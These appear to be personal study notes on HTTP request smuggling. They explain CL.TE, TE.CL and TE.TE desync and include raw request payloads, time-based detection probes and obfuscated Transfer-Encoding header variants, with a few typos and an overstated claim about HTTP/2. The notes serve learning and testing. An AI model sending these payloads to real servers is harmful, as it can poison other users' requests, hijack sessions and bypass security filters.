## HTTP Request Smuggling


**The Core Mechanism:** HTTP Request Smuggling (HRS) is a high-impact attack that exploits discrepancies in how a **Front-end server** (like a CDN or Load Balancer) and a **Back-end server** interpret the boundaries of HTTP requests sent over the same connection.

**Key Implications:**
- **Interference:** It allows an attacker to smuggle a malicious request into the server's processing queue.
- **User Compromise:** The smuggled request often "attaches" itself to the next legitimate user's request, leading to session hijacking or sensitive data exposure.
- **Security Bypass:** Since the front-end doesn't "see" the smuggled request, it bypasses security filters (WAFs) and access controls.
## How do HTTP request smuggling vulnerabilities arise?
Most of the times its because HTTP 1/1 Protocol and how it specify where a request ends with two headers :
- `Content-Length` specify the length in Bytes
- `Transfer-Encoding` Specify the message body uses chunked encoding
	- chunk tells the server what size to expect in hexadecimal
## The attack logic
when sending the two headers and one server read `CT` and the other read `TE`
classic request smuggling involve placing both 
	1.  **CL.TE**
	2. **TE.CL**
	3. **TE.TE**
		`HTTP/2 Is immune to Req smuggling `but  many sites have an HTTP/2-speaking front-end server but deploy it to in front of back-end infrastructure that only supports HTTP/1 
### CL.TE vulnerabilities
the front uses `CT` and the back uses `TE` 
```HTTP
POST / HTTP/1.1
Host: vulnerable-website.com
Content-Length: 13
Transfer-Encoding: chunked

0
SMUGGLED
```
1. Front end server reads `CL` as 13 and count from this 0 to the end of `SMUGGLED` word and find it 13 then forward all the req to back-end
2. The back-end read `TE` and find it 0 so this the end of the request.
3. `SMUGGLED` stay in the memory (Buffer) because it's after the `0`
4. when another user request `GET /home` it get append to the last request ---> `SMUGGLED /home`
#### Time-based Detection
  Detecting CL.TE without causing damage to the server 
```HTTP
POST / HTTP/1.1
Host: example.com
Content-Type: application/x-www-form-urlencoded
Content-Length: 4
Transfer-Encoding: chunked

1
A
X
[\r\n]
```
The front will tale firs 4 bytes `1[\r\n]A[\r\n]` and forwarded to the back
it will wait for the end of chunk causing time delay
### TE.CL vulnerabilities
`Unselect Update CL option from Burp`

```HTTP
POST / HTTP/1.1 
Host: vulnerable-website.com 
Content-Length: 3 
Transfer-Encoding: chunked
 
8 
SMUGGLED 
0
```
`Add double enter \r\n`
### Time-based
```HTTP
POST / HTTP/1.1
Host: example.com
Transfer-Encoding: chunked
Content-Length: 6
0

x
```
### TE.TE behavior: obfuscating the TE header
Transfer-Encoding: chunked
Transfer-Encoding: xchunked

Transfer-Encoding : chunked

Transfer-Encoding: [tab]chunked